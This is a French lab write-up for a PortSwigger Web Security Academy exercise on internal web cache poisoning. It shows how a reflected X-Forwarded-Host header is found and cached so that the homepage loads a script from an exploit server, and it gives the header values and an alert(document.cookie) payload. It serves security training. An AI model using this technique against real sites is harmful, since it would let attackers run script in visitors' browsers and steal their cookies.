---
icon: face-woozy
---

# Empoisonnement du cache interne

### Internal cache poisoning

{% embed url="https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-internal" %}

Ce laboratoire est vulnérable à l’empoisonnement du cache web et utilise plusieurs couches de mise en cache.\
Un utilisateur visite régulièrement la page d’accueil du site avec Chrome.

L’objectif est d’empoisonner le **cache interne** afin que la page d’accueil exécute `alert(document.cookie)` dans le navigateur de la victime.

**Analyse initiale**

Nous interceptons la requête vers la racine (`/`) et l’analysons avec **Param Miner**

<figure><img src="../../.gitbook/assets/{45C86D99-CFCA-426B-A21B-D50AB40AE16B}.png" alt=""><figcaption></figcaption></figure>

**Observation du comportement**

Lorsque nous ajoutons l’en-tête suivant à la requête :

<figure><img src="../../.gitbook/assets/{9F7F7EF1-D66D-4743-843C-4CC01D08724A}.png" alt=""><figcaption></figcaption></figure>

Nous constatons que la réponse du serveur reflète cette valeur.

```http
X-Forwarded-Host: test.com
```

<figure><img src="../../.gitbook/assets/{A03C2EB7-E5ED-45A7-A18B-77D763D71D8E}.png" alt=""><figcaption></figcaption></figure>

Cependant, cette modification n’est visible que si l’en-tête est conservée à travers les requêtes internes.

En envoyant de nombreuses requêtes avec cette en-tête, le serveur finit par **mettre en cache la réponse interne**.

**Impact sur le contenu mis en cache**

Un script initialement chargé sous la forme :

{% code overflow="wrap" %}
```html
<script src=
//0a3e00ba04f2869b810cbcb30088000a.web-security-academy.net/js/geolocate.js?callback=loadCountry>
</script>
```
{% endcode %}

Est transformé, après empoisonnement du cache, en :

```html
<script src=
//test.com/js/geolocate.js?callback=loadCountry>
</script>
```

```javascript
<script>alert(document.cookie)</script>
```

<figure><img src="../../.gitbook/assets/{A417B41A-81DE-4C6C-BBD9-333A3983B323}.png" alt=""><figcaption></figcaption></figure>

La source du script dépend désormais de la valeur injectée via `X-Forwarded-Host`.

```http
X-Forwarded-Host: exploit-0a27006104d786ef8150bbc601bd0070.exploit-server.net
```

Le cache interne est empoisonné avec une réponse malveillante.\
Lorsque la victime visite la page d’accueil, le navigateur charge le script depuis notre serveur, ce qui entraîne l’exécution de :

```javascript
alert(document.cookie)
```
